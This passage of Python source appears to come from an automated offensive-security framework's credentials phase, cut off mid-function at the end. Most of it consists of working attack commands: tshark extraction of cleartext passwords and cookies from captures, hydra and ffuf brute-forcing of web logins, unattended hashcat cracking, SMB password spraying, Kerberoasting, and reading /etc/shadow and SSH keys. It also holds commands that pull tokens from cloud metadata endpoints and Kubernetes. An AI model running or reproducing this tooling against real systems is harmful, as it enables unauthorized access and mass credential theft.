        ], network=False),
        op("Ftp Creds", "credentials_pcap_ftp.txt", [
            ("printf", "printf 'ftp\\n' > {tmp}"),
            ("tshark", "tshark -r '{capture}' -Y 'ftp.request.command==USER or ftp.request.command==PASS' -T fields -e ftp.request.command -e ftp.request.arg 2>/dev/null >> {tmp}"),
            cl("USER|PASS"),
        ], network=False),
        op("Smtp Pop", "credentials_pcap_smtp.txt", [
            ("printf", "printf 'smtp\\n' > {tmp}"),
            ("tshark", "tshark -r '{capture}' -Y 'smtp.auth or pop.request' -T fields -e smtp.auth.username -e smtp.auth.password 2>/dev/null >> {tmp}"),
            cl("[A-Za-z]"),
        ], network=False),
        op("Kerberos Tickets", "credentials_pcap_krb.txt", [
            ("printf", "printf 'krb\\n' > {tmp}"),
            ("tshark", "tshark -r '{capture}' -Y 'kerberos' -T fields -e kerberos.CNameString 2>/dev/null | sort -u >> {tmp}"),
            cl("^[A-Za-z]"),
        ], network=False),
        op("Ldap Bind", "credentials_pcap_ldap.txt", [
            ("printf", "printf 'ldap\\n' > {tmp}"),
            ("tshark", "tshark -r '{capture}' -Y 'ldap.bindRequest_element' -T fields -e ldap.name 2>/dev/null >> {tmp}"),
            cl("cn=|uid="),
        ], network=False),
        op("Cookie Extract", "credentials_pcap_cookie.txt", [
            ("printf", "printf 'cookie\\n' > {tmp}"),
            ("tshark", "tshark -r '{capture}' -Y 'http.cookie' -T fields -e http.cookie 2>/dev/null | sort -u | head -30 >> {tmp}"),
            cl("="),
        ], network=False),
        op("Basic Decode", "credentials_pcap_decode.txt", [
            ("printf", "printf 'decode\\n' > {tmp}"),
            ("bash", "tshark -r '{capture}' -Y 'http.authorization' -T fields -e http.authorization 2>/dev/null | head -5 | sed 's/Basic //' | while read -r b; do echo \"$b\" | base64 -d 2>/dev/null; echo; done >> {tmp}"),
            cl(":"),
        ], network=False),
        op("Pcap Bundle", "credentials_pcap_bundle.txt", [
            ("printf", "printf 'bundle\\n' > {tmp}"),
            ("bash", "cat {outdir}/credentials_pcap_*.txt 2>/dev/null | grep -vE '^cap=' | sort -u > {artifacts}/pcap_creds.txt"),
            ("sha256sum", "sha256sum {artifacts}/pcap_creds.txt >> {tmp}"),
            cl("^[0-9a-f]{32}"),
        ], artifact=("{artifacts}/pcap_creds.txt", "txt"), network=False),
    ])

cap("credentials.login-autopwn", "LOGIN AUTOPWN",
    "End to end autonomous login cracking with lockout control",
    "R3", "screaming", [{"key": "url", "type": "url", "required": True},
                        {"key": "username", "type": "username", "required": False, "default": "admin"}], [
        op("Surface Map", "credentials_autopwn_surface.txt", [
            seed_u(),
            ("bash", "for p in / /login /admin /signin /auth /user/login /api/login; do code=$(curl -sk -o /dev/null -w '%{http_code}' --max-time 8 '{url}'$p); echo \"$code $p\"; done >> {tmp}"),
            cl("^200 /|^401 /|^302 /"),
        ]),
        op("Form Extract", "credentials_autopwn_form.txt", [
            seed_u(),
            ("bash", "curl -sk --max-time 15 '{url}' > {artifacts}/page.html"),
            ("bash", "grep -oiE '<form[^>]*>|name=\"[^\"]+\"|type=\"password\"' {artifacts}/page.html | head -20 >> {tmp}"),
            cl("form|password|name="),
        ], artifact=("{artifacts}/page.html", "html")),
        op("Action Extract", "credentials_autopwn_action.txt", [
            seed_u(),
            ("bash", "grep -oiE 'action=\"[^\"]*\"' {artifacts}/page.html 2>/dev/null | sed 's/action=//;s/\"//g' | head -3 > {artifacts}/actions.txt"),
            ("bash", "cat {artifacts}/actions.txt >> {tmp} 2>/dev/null"),
            cl("^/"),
        ], artifact=("{artifacts}/actions.txt", "txt")),
        op("Field Pair", "credentials_autopwn_fields.txt", [
            seed_u(),
            ("bash", "grep -oiE 'name=\"[^\"]+\"' {artifacts}/page.html 2>/dev/null | sed 's/name=//;s/\"//g' | head -4 > {artifacts}/names.txt"),
            ("bash", "paste -sd'&' {artifacts}/names.txt | sed 's/$/=1/' >> {tmp}"),
            cl("="),
        ], artifact=("{artifacts}/names.txt", "txt")),
        op("Failure Baseline", "credentials_autopwn_fail.txt", [
            seed_u(),
            ("bash", "curl -sk --max-time 15 -d 'username=zzq&password=zzq123' '{url}' | grep -oiE 'invalid|incorrect|failed|denied|wrong' | sort -u | head -3 > {artifacts}/failstr.txt"),
            ("bash", "cat {artifacts}/failstr.txt >> {tmp} 2>/dev/null"),
            cl("invalid|incorrect|failed|denied"),
        ], artifact=("{artifacts}/failstr.txt", "txt")),
        op("Throttled Crack", "credentials_autopwn_crack.txt", [
            seed_u(),
            ("bash", "f=$(head -1 {artifacts}/failstr.txt 2>/dev/null); f=${f:-invalid}"),
            ("hydra", "hydra -l '{username}' -P {wl:passwords} -t 4 -W 1 -f '{rhost}' http-post-form '/:username=^USER^&password=^PASS^:F=$f' >> {tmp} 2>&1"),
            cl("password:|host:"),
        ], success="password:", timeout_class="long"),
        op("Aggressive Crack", "credentials_autopwn_aggressive.txt", [
            seed_u(),
            ("bash", "f=$(head -1 {artifacts}/failstr.txt 2>/dev/null); f=${f:-invalid}"),
            ("hydra", "hydra -l '{username}' -P {wl:passwords} -t 20 -f '{rhost}' http-post-form '/:username=^USER^&password=^PASS^:F=$f' >> {tmp} 2>&1"),
            cl("password:|host:"),
        ], timeout_class="long"),
        op("User Sweep", "credentials_autopwn_users.txt", [
            seed_u(),
            ("bash", "f=$(head -1 {artifacts}/failstr.txt 2>/dev/null); f=${f:-invalid}"),
            ("hydra", "hydra -L {wl:users} -p '{password}' -t 6 -f '{rhost}' http-post-form '/:username=^USER^&password=^PASS^:F=$f' >> {tmp} 2>&1"),
            cl("password:|host:"),
        ], timeout_class="long"),
        op("Ffuf Confirm", "credentials_autopwn_ffuf.txt", [
            seed_u(),
            ("ffuf", "ffuf -u '{url}' -X POST -d 'username={username}&password=FUZZ' -w {wl:passwords} -mc all -fs 0 -t 8 -s >> {tmp} 2>&1"),
            cl("^[a-z0-9]"),
        ], timeout_class="long"),
        op("Session Prove", "credentials_autopwn_prove.txt", [
            seed_u(),
            ("bash", "curl -sk -c {artifacts}/jar.txt -o /dev/null -w '%{http_code}\\n' --max-time 15 -d 'username={username}&password={password}' '{url}' >> {tmp}"),
            ("bash", "curl -sk -b {artifacts}/jar.txt -o /dev/null -w '%{http_code}\\n' --max-time 15 '{url}' >> {tmp}"),
            cl("^[0-9]{3}"),
        ], artifact=("{artifacts}/jar.txt", "txt")),
        op("Cred Record", "credentials_autopwn_record.txt", [
            seed_u(),
            ("bash", "printf '%s:%s\\n' '{username}' '{password}' > {artifacts}/login_cred.txt"),
            ("bash", "cat {artifacts}/login_cred.txt >> {tmp} 2>/dev/null"),
            cl(":"),
        ], artifact=("{artifacts}/login_cred.txt", "txt")),
    ], timeout=3600)

cap("credentials.hash-crack-autopilot", "HASH CRACK AUTOPILOT",
    "Detect, triage and crack a hash file unattended",
    "R2", "silent", [{"key": "hashes", "type": "file", "required": True}], [
        op("Intake", "credentials_autopilot_intake.txt", [
            ("printf", "printf 'intake\\n' > {tmp}"),
            ("bash", "wc -l '{hashes}' >> {tmp}"),
            ("bash", "head -3 '{hashes}' >> {tmp}"),
            cl("[0-9a-f]{8,}"),
        ], network=False),
        op("Type Detect", "credentials_autopilot_type.txt", [
            ("printf", "printf 'type\\n' > {tmp}"),
            ("bash", "head -1 '{hashes}' | hashid -m 2>/dev/null >> {tmp}"),
            cl("hashcat|Mode"),
        ], network=False),
        op("Auto Mode", "credentials_autopilot_mode.txt", [
            ("printf", "printf 'mode\\n' > {tmp}"),
            ("bash", "head -1 '{hashes}' | hashid -m 2>/dev/null | grep -oE '\\-m [0-9]+' | grep -oE '[0-9]+' | head -1 > {artifacts}/automode.txt"),
            ("bash", "cat {artifacts}/automode.txt >> {tmp} 2>/dev/null"),
            cl("^[0-9]+"),
        ], artifact=("{artifacts}/automode.txt", "txt"), network=False),
        op("Dictionary Pass", "credentials_autopilot_dict.txt", [
            ("printf", "printf 'dict\\n' > {tmp}"),
            ("bash", "m=$(cat {artifacts}/automode.txt 2>/dev/null); hashcat -m \"${m:-0}\" -a 0 '{hashes}' {wl:rockyou} --quiet --potfile-path {artifacts}/pot >> {tmp} 2>&1"),
            cl("Recovered|Exhausted"),
        ], timeout_class="long", network=False),
        op("Rule Pass", "credentials_autopilot_rules.txt", [
            ("printf", "printf 'rules\\n' > {tmp}"),
            ("bash", "m=$(cat {artifacts}/automode.txt 2>/dev/null); hashcat -m \"${m:-0}\" -a 0 '{hashes}' {wl:rockyou} -r {wl:best64} --quiet --potfile-path {artifacts}/pot >> {tmp} 2>&1"),
            cl("Recovered|Exhausted"),
        ], timeout_class="long", network=False),
        op("Mask Pass", "credentials_autopilot_mask.txt", [
            ("printf", "printf 'mask\\n' > {tmp}"),
            ("bash", "m=$(cat {artifacts}/automode.txt 2>/dev/null); hashcat -m \"${m:-0}\" -a 3 '{hashes}' '?a?a?a?a?a?a?a?a' --increment --quiet --potfile-path {artifacts}/pot >> {tmp} 2>&1"),
            cl("Recovered|Exhausted"),
        ], timeout_class="long", network=False),
        op("Progress", "credentials_autopilot_progress.txt", [
            ("printf", "printf 'progress\\n' > {tmp}"),
            ("bash", "m=$(cat {artifacts}/automode.txt 2>/dev/null); total=$(wc -l < '{hashes}'); done=$(hashcat -m \"${m:-0}\" '{hashes}' --show --potfile-path {artifacts}/pot 2>/dev/null | wc -l); echo \"cracked=$done total=$total\" >> {tmp}"),
            cl("cracked="),
        ], network=False),
        op("Left", "credentials_autopilot_left.txt", [
            ("printf", "printf 'left\\n' > {tmp}"),
            ("bash", "m=$(cat {artifacts}/automode.txt 2>/dev/null); hashcat -m \"${m:-0}\" '{hashes}' --left --potfile-path {artifacts}/pot 2>/dev/null > {artifacts}/left.txt; wc -l {artifacts}/left.txt >> {tmp}"),
            cl("^[0-9]"),
        ], artifact=("{artifacts}/left.txt", "txt"), network=False),
        op("Cracked List", "credentials_autopilot_cracked.txt", [
            ("printf", "printf 'cracked\\n' > {tmp}"),
            ("bash", "m=$(cat {artifacts}/automode.txt 2>/dev/null); hashcat -m \"${m:-0}\" '{hashes}' --show --potfile-path {artifacts}/pot 2>/dev/null > {artifacts}/cracked.txt"),
            ("bash", "cat {artifacts}/cracked.txt >> {tmp} 2>/dev/null"),
            cl(":"),
        ], artifact=("{artifacts}/cracked.txt", "txt"), network=False),
        op("Timing", "credentials_autopilot_timing.txt", [
            ("printf", "printf 'timing\\n' > {tmp}"),
            ("bash", "m=$(cat {artifacts}/automode.txt 2>/dev/null); timeout 20 hashcat -b -m \"${m:-0}\" 2>/dev/null | grep -i 'H/s' >> {tmp}"),
            cl("H/s"),
        ], network=False),
        op("Report", "credentials_autopilot_report.txt", [
            ("printf", "printf 'report\\n' > {tmp}"),
            ("bash", "m=$(cat {artifacts}/automode.txt 2>/dev/null); { echo \"mode=$m\"; echo \"total=$(wc -l < '{hashes}')\"; echo \"cracked=$(hashcat -m \"${m:-0}\" '{hashes}' --show --potfile-path {artifacts}/pot 2>/dev/null | wc -l)\"; } > {artifacts}/autopilot_report.txt"),
            ("bash", "cat {artifacts}/autopilot_report.txt >> {tmp}"),
            cl("mode=|cracked="),
        ], artifact=("{artifacts}/autopilot_report.txt", "txt"), network=False),
        op("Bundle", "credentials_autopilot_bundle.txt", [
            ("printf", "printf 'bundle\\n' > {tmp}"),
            ("bash", "{ cat '{hashes}'; echo '# cracked'; hashcat -m \"$(cat {artifacts}/automode.txt 2>/dev/null)\" '{hashes}' --show --potfile-path {artifacts}/pot 2>/dev/null; } > {artifacts}/autopilot_bundle.txt"),
            ("sha256sum", "sha256sum {artifacts}/autopilot_bundle.txt >> {tmp}"),
            cl("^[0-9a-f]{32}"),
        ], artifact=("{artifacts}/autopilot_bundle.txt", "txt"), network=False),
    ], timeout=3600)

cap("credentials.credential-report", "CREDENTIAL REPORT",
    "Aggregate credential findings into a handoff bundle",
    "R0", "silent", [], [
        op("Collect Outputs", "credentials_report_collect.txt", [
            ("printf", "printf 'collect\\n' > {tmp}"),
            ("bash", "ls -1 {outdir}/*.txt 2>/dev/null | grep -v report >> {tmp}"),
            cl("^/"),
        ], network=False),
        op("Count Findings", "credentials_report_counts.txt", [
            ("printf", "printf 'counts\\n' > {tmp}"),
            ("bash", "for f in {outdir}/*.txt; do case \"$f\" in *report*) continue;; esac; printf '%s %s\\n' \"$(grep -c . \"$f\" 2>/dev/null)\" \"$(basename $f)\"; done >> {tmp}"),
            cl("^[0-9]+ "),
        ], network=False),
        op("Valid Creds", "credentials_report_valid.txt", [
            ("printf", "printf 'valid\\n' > {tmp}"),
            ("bash", "grep -rhiE 'SUCCESS|Pwn3d|password:|uid=' {outdir}/*.txt 2>/dev/null | sort -u | head -60 >> {tmp}"),
            cl("SUCCESS|Pwn3d|password:|uid="),
        ], network=False),
        op("Hashes Found", "credentials_report_hashes.txt", [
            ("printf", "printf 'hashes\\n' > {tmp}"),
            ("bash", "grep -rhoE '[0-9a-f]{32}|\\$krb5[a-z]+\\$[^ ]+|\\$2[aby]\\$[^ ]+' {outdir}/*.txt 2>/dev/null | sort -u | head -60 >> {tmp}"),
            cl("[0-9a-f]{32}|krb5"),
        ], network=False),
        op("Secrets Found", "credentials_report_secrets.txt", [
            ("printf", "printf 'secrets\\n' > {tmp}"),
            ("bash", "grep -rhoE 'AKIA[0-9A-Z]{16}|gh[pousr]_[A-Za-z0-9]{20,}|xox[baprs]-[A-Za-z0-9-]+|sk_live_[A-Za-z0-9]+' {outdir}/*.txt 2>/dev/null | sort -u | head -40 >> {tmp}"),
            cl("AKIA|gh|sk_live|xox"),
        ], network=False),
        op("Score", "credentials_report_score.txt", [
            ("printf", "printf 'score\\n' > {tmp}"),
            ("bash", "printf 'valid=%s hashes=%s secrets=%s\\n' \"$(grep -rliE 'SUCCESS|Pwn3d' {outdir}/*.txt 2>/dev/null | wc -l)\" \"$(grep -rloE '[0-9a-f]{32}' {outdir}/*.txt 2>/dev/null | wc -l)\" \"$(grep -rloE 'AKIA|gh[pousr]_' {outdir}/*.txt 2>/dev/null | wc -l)\" >> {tmp}"),
            cl("valid="),
        ], network=False),
        op("Empty Files", "credentials_report_empty.txt", [
            ("printf", "printf 'empty\\n' > {tmp}"),
            ("bash", "for f in {outdir}/*.txt; do [ -s \"$f\" ] || echo \"empty $(basename $f)\"; done >> {tmp}"),
            cl("empty"),
        ], network=False),
        op("Bundle", "credentials_report_bundle.txt", [
            ("printf", "printf 'bundle\\n' > {tmp}"),
            ("bash", "{ echo \"phase=credentials version=%s\"; echo '# valid'; head -40 {outdir}/credentials_report_valid.txt 2>/dev/null; echo '# hashes'; head -40 {outdir}/credentials_report_hashes.txt 2>/dev/null; } > {artifacts}/cred_report.txt"),
            ("sha256sum", "sha256sum {artifacts}/cred_report.txt >> {tmp}"),
            cl("^[0-9a-f]{32}"),
        ], artifact=("{artifacts}/cred_report.txt", "txt"), network=False),
        op("Manifest Note", "credentials_report_manifest.txt", [
            ("printf", "printf 'note\\n' > {tmp}"),
            ("bash", "printf '{\"phase\":\"credentials\",\"version\":\"%s\"}\\n' >> {tmp}"),
            cl("^\\{"),
        ], network=False),
        op("Tree", "credentials_report_tree.txt", [
            ("printf", "printf 'tree\\n' > {tmp}"),
            ("bash", "find {outdir} -maxdepth 1 -type f | head -60 >> {tmp}"),
            cl("^/"),
        ], network=False),
        op("Verify", "credentials_report_verify.txt", [
            ("printf", "printf 'verify\\n' > {tmp}"),
            ("bash", "ls -la {artifacts}/ 2>/dev/null | head -20 >> {tmp}"),
            cl("^[d-]"),
        ], network=False),
    ], network=False)


WORDLISTS = {
    "users": [USERS_WL, "/usr/share/seclists/Discovery/DNS/namelist.txt"],
    "passwords": [PASS_WL, ROCKYOU],
    "rockyou": [ROCKYOU, PASS_WL],
    "best64": [BEST64, "/usr/share/hashcat/rules/d3ad0ne.rule"],
}

FALLBACKS = {
    "users": ["admin", "administrator", "root", "user", "test", "guest", "operator", "backup", "svc", "sqlservice", "webmaster", "info"],
    "passwords": ["admin", "password", "Password1", "admin123", "root", "toor", "123456", "changeme", "letmein", "welcome", "qwerty", "administrator", "Passw0rd!", "Summer2024!", "Winter2024!"],
    "rockyou": ["123456", "password", "12345678", "qwerty", "abc123", "letmein", "monkey", "dragon", "master", "admin"],
    "best64": ["s", "$1", "$2", "$3", "c", "u", "l", "r", "^", "d"],
}


def pick_wordlist(key, run_dir):
    for path in WORDLISTS.get(key, []):
        if os.path.isfile(path):
            return path
    path = os.path.join(run_dir, "fallback-%s.txt" % key)
    if not os.path.isfile(path):
        with open(path, "w", encoding="utf-8") as f:
            f.write("\n".join(FALLBACKS.get(key, ["index"])) + "\n")
    return path


class Ctx:
    def __init__(self, target, inputs, run_dir):
        self.inputs = dict(inputs or {})
        self.run_dir = run_dir
        self.artifacts = os.path.join(run_dir, "artifacts")
        self.payload_dir = payload_dir()
        os.makedirs(run_dir, exist_ok=True)
        os.makedirs(self.artifacts, exist_ok=True)
        os.makedirs(self.payload_dir, exist_ok=True)
        t = (target or "").strip()
        u = t if "://" in t else ("http://" + t if t else "http://127.0.0.1")
        p = urllib.parse.urlsplit(u)
        host = p.hostname or t or "127.0.0.1"
        scheme = p.scheme or "http"
        port = str(p.port or (443 if scheme == "https" else 80))
        self.vars = {
            "target": t,
            "url": t if "://" in t else "%s://%s" % (scheme, host),
            "host": host,
            "domain": host,
            "rhost": host,
            "ip": host,
            "scheme": scheme,
            "port": port,
            "root": "%s://%s" % (scheme, host),
            "base": "%s://%s:%s" % (scheme, host, port),
            "outdir": run_dir,
            "artifacts": self.artifacts,
            "payload_dir": self.payload_dir,
            "lhost": default_lhost(),
            "lport": default_lport(),
            "username": "admin",
            "password": "",
            "user": "admin",
            "hash": "",
            "hashes": "",
            "mode": "",
            "key": "",
            "archive": "",
            "capture": "",
            "path": "/home",
            "bucket": "",
            "token": "",
            "login_path": "/login",
            "payload": "",
        }
        for k, v in self.inputs.items():
            if v not in (None, ""):
                self.vars[k] = str(v)
        if self.vars.get("login_path") in ("", None):
            self.vars["login_path"] = "/login"

    def resolve(self, s):
        if s is None:
            return ""
        out = str(s)

        def repl(m):
            key = m.group(1)
            if key.startswith("wl:"):
                return pick_wordlist(key[3:], self.run_dir)
            return str(self.vars.get(key, ""))

        return re.sub(r"\{([a-z:_]+)\}", repl, out)


def store_artifact(src, cap_id, action, target, ext):
    os.makedirs(payload_dir(), exist_ok=True)
    ts = time.strftime("%Y%m%dT%H%M%SZ", time.gmtime())
    name = "__".join([slug(cap_id.split(".")[-1]), slug(action), slug(target or "local"), ts,
                      hashlib.sha1(("%s%s%s" % (cap_id, action, time.time())).encode()).hexdigest()[:6]])
    dst = os.path.join(payload_dir(), name + "." + (ext or "txt").lstrip("."))
    shutil.copy2(src, dst)
    return dst


def run_op(ctx, capdef, opdef):
    out = os.path.join(ctx.run_dir, opdef["out_file"])
    raw = out + ".raw"
    tmp = os.path.join(ctx.run_dir, opdef["out_file"] + ".tmp")
    for p in (out, raw, tmp):
        open(p, "w", encoding="utf-8").close()
    failures = []
    for binary, cmd in opdef["steps"]:
        rendered = ctx.resolve(cmd).replace("{out}", out).replace("{tmp}", tmp)
        with open(raw, "a", encoding="utf-8") as rf:
            rf.write("### PROVIDER: %s\n### CMD: %s\n" % (binary, rendered))
        if binary not in ("clean", "printf") and shutil.which(binary) is None:
            with open(raw, "a", encoding="utf-8") as rf:
                rf.write("### END PROVIDER: %s (exit=127 missing)\n\n" % binary)
            failures.append(binary + ":missing")
            continue
        t0 = time.time()
        try:
            proc = subprocess.run(rendered, shell=True, cwd=ctx.run_dir, text=True,
                                  capture_output=True, timeout=int(opdef["timeout"]))
            rc = proc.returncode
            stdout = proc.stdout or ""
            stderr = proc.stderr or ""
        except subprocess.TimeoutExpired as exc:
            rc = 124
            stdout = exc.stdout or ""
            stderr = "TIMEOUT"
        except Exception as exc:
            rc = 1
            stdout = ""
            stderr = "ERROR %s" % exc
        elapsed = round(time.time() - t0, 2)
        with open(raw, "a", encoding="utf-8") as rf:
            if stdout:
                rf.write(stdout if stdout.endswith("\n") else stdout + "\n")
            if stderr:
                rf.write(stderr if stderr.endswith("\n") else stderr + "\n")
            rf.write("### END PROVIDER: %s (exit=%s elapsed=%ss)\n\n" % (binary, rc, elapsed))
        if rc != 0 and binary != "clean":
            failures.append("%s:exit%s" % (binary, rc))
        if stdout and binary != "clean":
            with open(tmp, "a", encoding="utf-8") as tf:
                tf.write(stdout if stdout.endswith("\n") else stdout + "\n")
    lines = []
    seen = set()
    for src in (tmp, out):
        if not os.path.exists(src):
            continue
        with open(src, "r", encoding="utf-8", errors="ignore") as f:
            for line in f:
                line = line.rstrip()
                if not line:
                    continue
                key = line.lower()
                if key in seen:
                    continue
                seen.add(key)
                lines.append(line)
    header = ["target: %s" % ctx.vars["target"], "action: %s:%s" % (capdef["id"], opdef["name"])]
    with open(out, "w", encoding="utf-8") as f:
        f.write("\n".join(header + lines) + "\n")
    artifact = opdef.get("artifact")
    if artifact:
        src = ctx.resolve(artifact[0])
        if os.path.exists(src) and os.path.getsize(src) > 0:
            saved = store_artifact(src, capdef["id"], opdef["name"], ctx.vars.get("target"), artifact[1])
            with open(out, "a", encoding="utf-8") as f:
                f.write("\nartifact_path: %s\nartifact_sha256: %s\n" % (saved, sha256_file(saved)))
            lines.append("artifact_path: " + saved)
    digest = hashlib.sha256(open(out, "rb").read()).hexdigest()
    with open(out + ".sha256", "w", encoding="utf-8") as f:
        f.write(digest + "\n")
    with open(os.path.join(ctx.run_dir, opdef["out_file"] + ".failures.txt"), "w", encoding="utf-8") as f:
        f.write("\n".join(failures) + ("\n" if failures else ""))
    print("\n".join(lines) if lines else "empty_reason: no results for %s:%s" % (capdef["id"], opdef["name"]))
    print("\n[out_file] %s" % out)
    print("[raw_file] %s" % raw)
    print("[sha256] %s" % digest)
    print("[results] %d" % len(lines))
    for line in lines:
        if line.startswith("artifact_path: "):
            print("[artifact] %s" % line.split(": ", 1)[1])
    if failures:
        print("[provider_failures] %s" % ",".join(failures))
    return 0


def _normalize_manifest(m):
    for c in m.get('capabilities', []):
        c['label'] = ' '.join(str(c.get('label','')).upper().split())
        # normalize cap inputs
        norm_inputs=[]
        for inp in c.get('inputs', []) or []:
            if isinstance(inp,str):
                norm_inputs.append({"key":inp,"type":"text","required":False,"default":"","help":inp})
            else:
                norm_inputs.append(inp)
        c['inputs']=norm_inputs
        for o in c.get('operations', []):
            o['name'] = ' '.join(str(o.get('name','')).upper().split())
            if 'label' in o:
                o['label'] = ' '.join(str(o.get('label','')).upper().split())
            nin=[]
            for inp in o.get('inputs', []) or []:
                if isinstance(inp,str):
                    nin.append({"key":inp,"type":"text","required":False,"default":"","help":inp})
                elif isinstance(inp,dict):
                    if "key" not in inp and "name" in inp:
                        inp["key"]=inp.pop("name")
                    nin.append(inp)
                else:
                    pass
            if nin:
                o['inputs']=nin
    return m

def build_manifest():
    providers = {}
    caps = []
    for c in CAPS:
        ops = []
        for o in c["operations"]:
            input_keys = o["inputs"] or [i["key"] for i in c["inputs"]]
            args = ["--run", "--capability", c["id"], "--action", o["name"], "--target", "{target}"]
            for key in input_keys:
                if key == "target":
                    continue
                args += ["--" + key, "{%s}" % key]
            op_inputs = []
            for key in input_keys:
                spec = next((i for i in c.get("inputs",[]) if i.get("key")==key), None)
                if spec:
                    op_inputs.append(spec)
                else:
                    op_inputs.append({"key": key, "type": "text", "required": False, "default": "", "help": key})
            entry = {
                "name": o["name"],
                "label": o["label"],
                "timeout": o["timeout"],
                "parser": o["parser"],
                "out_file": o["out_file"],
                "inputs": op_inputs,
                "runner": RUNNER,
                "binary": BINARY,
                "args": args,
                "output": o["output"],
                "network": o["network"],
                "post": o["post"],
                "post_inputs": o["post_inputs"],
                "success_regex": o["success_regex"],
                "failure_regex": o["failure_regex"],
                "timeout_class": o["timeout_class"],
                "noise": o["noise"],
                "opsec_safe": o["opsec_safe"],
                "idempotent": o["idempotent"],
            }
            for b, _ in o["steps"]:
                if b not in ("clean", "printf"):
                    providers[b] = b
            ops.append(entry)
        caps.append({
            "id": c["id"],
            "phase": c["phase"],
            "label": c["label"],
            "summary": c["summary"],
            "risk": c["risk"],
            "noise": c["noise"],
            "mitre": c["mitre"],
            "platforms": c["platforms"],
            "privileges": c["privileges"],
            "network": c["network"],
            "parser": c["parser"],
            "timeout": c["timeout"],
            "opsec_safe": c["opsec_safe"],
            "schema": c["schema"],
            "requires_artifacts": c["requires_artifacts"],
            "provides": c["provides"],
            "inputs": c["inputs"],
            "operations": ops,
        })
    return {
        "schema": 3,
        "phase": PHASE,
        "capabilities": caps,
        "providers": [{"name": k, "binary": k} for k in sorted(providers)],
    }


def parse_argv(argv):
    out = {}
    i = 0
    while i < len(argv):
        a = argv[i]
        if a.startswith("--"):
            key = a[2:]
            if "=" in key:
                k, v = key.split("=", 1)
                out[k] = v
                i += 1
                continue
            if i + 1 < len(argv) and not argv[i + 1].startswith("--"):
                out[key] = argv[i + 1]
                i += 2
            else:
                out[key] = "true"
                i += 1
            continue
        i += 1
    return out


def find_cap(cid):
    for c in CAPS:
        if c["id"] == cid or norm(c["id"]) == norm(cid):
            return c
    for c in CAPS:
        if norm(cid) in norm(c["id"]):
            return c
    raise SystemExit("unknown capability: %s" % cid)


def find_op(capdef, name):
    for o in capdef["operations"]:
        if o["name"] == name or norm(o["name"]) == norm(name):
            return o
    for o in capdef["operations"]:
        if norm(name) in norm(o["name"]) or norm(o["name"]) in norm(name):
            return o
    raise SystemExit("unknown action: %s for %s" % (name, capdef["id"]))




# ---- v4.0.0 phase advancement runtime ----
V4_SCHEMA_VERSION = 4
V4_RESULT_SCHEMA = "84n.phase.result.v1"
V4_PHASE_ID = "credentials"
V4_ACCEPTS = ['hashes', 'sessions', 'shares', 'loot', 'urls', 'usernames', 'emails', 'credentials']
V4_ADVANCED = {'credentials.hash-cracking': [('Credential Material Router', 'credentials/material_router.txt', ['for h in \'{hash}\' \'{hashes}\'; do [ -n "$h" ] && echo "$h"; done > {tmp}', 'command -v hashid >/dev/null 2>&1 && head -5 {tmp} | while read h; do hashid "$h" 2>/dev/null | head -3; done || head -5 {tmp}', 'command -v john >/dev/null 2>&1 && head -5 {tmp} | while read h; do echo "$h" > {outdir}/hash.txt; john --wordlist=/usr/share/wordlists/rockyou.txt {outdir}/hash.txt 2>/dev/null | head -5; done || true'])], 'credentials.credential-dump-linux': [('Linux Harvest Ladder', 'credentials/linux_harvest.txt', ['cat /etc/passwd /etc/shadow 2>/dev/null | head -40', "env 2>/dev/null | grep -Ei 'pass|token|key|secret' | head -30; find /home /root /etc /var/www -maxdepth 4 -name 'id_rsa' -o -name '.env' -o -name 'config.php' 2>/dev/null | head -40", 'cat ~/.bash_history ~/.ssh/id_rsa 2>/dev/null | head -40'])], 'credentials.smb-auth-spray': [('Lockout Aware Spray Matrix', 'credentials/spray_matrix.txt', ["printf '%s\\n' '{username}' '{user}' > {outdir}/users.txt", 'for p in \'{password}\' password Password123 \'Password1\' admin; do [ -n "$p" ] && echo "$p"; done > {outdir}/passwords.txt', 'command -v nxc >/dev/null 2>&1 && head -3 {outdir}/users.txt | while read u; do head -3 {outdir}/passwords.txt | while read p; do timeout 8 nxc smb \'{rhost}\' -u "$u" -p "$p" 2>/dev/null | grep -E \'\\[\\+\\]\' | head -2; done; done || echo \'nxc-missing\''])], 'credentials.kerberoast': [('Kerberos AD Credential Pipeline', 'credentials/kerberos_pipeline.txt', ["command -v GetNPUsers.py >/dev/null 2>&1 && GetNPUsers.py '{domain}/' -dc-ip '{rhost}' -usersfile {outdir}/users.txt -no-pass 2>/dev/null | head -30 || true", "command -v GetUserSPNs.py >/dev/null 2>&1 && GetUserSPNs.py '{domain}/' -dc-ip '{rhost}' -request 2>/dev/null | head -30 || true", "printf 'domain=%s dc=%s\\n' '{domain}' '{rhost}'"])], 'credentials.credential-reuse-test': [('Credential Reuse Matrix', 'credentials/reuse_matrix.txt', ['for svc in ssh smb winrm rdp http; do echo "$svc {rhost} {username}:{password}"; done', "command -v sshpass >/dev/null 2>&1 && timeout 8 sshpass -p '{password}' ssh -o StrictHostKeyChecking=no -o ConnectTimeout=5 '{username}@{rhost}' id 2>/dev/null | head -5 || true", "timeout 8 curl -sk -m 6 -u '{username}:{password}' '{url}' 2>/dev/null | grep -Eo 'dashboard|admin|logout|welcome' | head -5 || true"])], 'credentials.secret-scan-filesystem': [('Secret Ladder Scan', 'credentials/secret_scan.txt', ["grep -RInE '(AKIA[0-9A-Z]{16}|gh[pousr]_[A-Za-z0-9]{20,}|sk_live_|password[[:space:]]*=|api[_-]?key[[:space:]]*=)' /etc /opt /srv /var/www /home /root 2>/dev/null | head -60", "find / -maxdepth 4 -name '.env' -o -name '*.env' -o -name 'config.json' 2>/dev/null | head -50"])], 'credentials.cloud-credential-probe': [('Cloud Metadata Credential Ladder', 'credentials/cloud_metadata.txt', ['for u in \'http://169.254.169.254/latest/meta-data/iam/security-credentials/\' \'http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token\' \'http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/\'; do echo "$u"; curl -s -m 4 -H \'Metadata: true\' "$u" 2>/dev/null | head -c 800; echo; done', "env 2>/dev/null | grep -Ei 'AWS_|AZURE_|GOOGLE_|KUBE|TOKEN' | head -40; cat /var/run/secrets/kubernetes.io/serviceaccount/token 2>/dev/null | head -c 300"])], 'credentials.credential-report': [('Credential Provenance Report', 'credentials/provenance_report.txt', ["find {outdir} -type f -name '*.txt' 2>/dev/null | sort | head -100", "find {outdir} -type f -name '*.txt' -exec cat {} + 2>/dev/null | grep -Eio '(valid|success|\\[\\+\\]|password|hash|token|key|credential)[^ ]*' | sort | uniq -c | sort -rn | head -80"])]}

def _v4_slug(s):
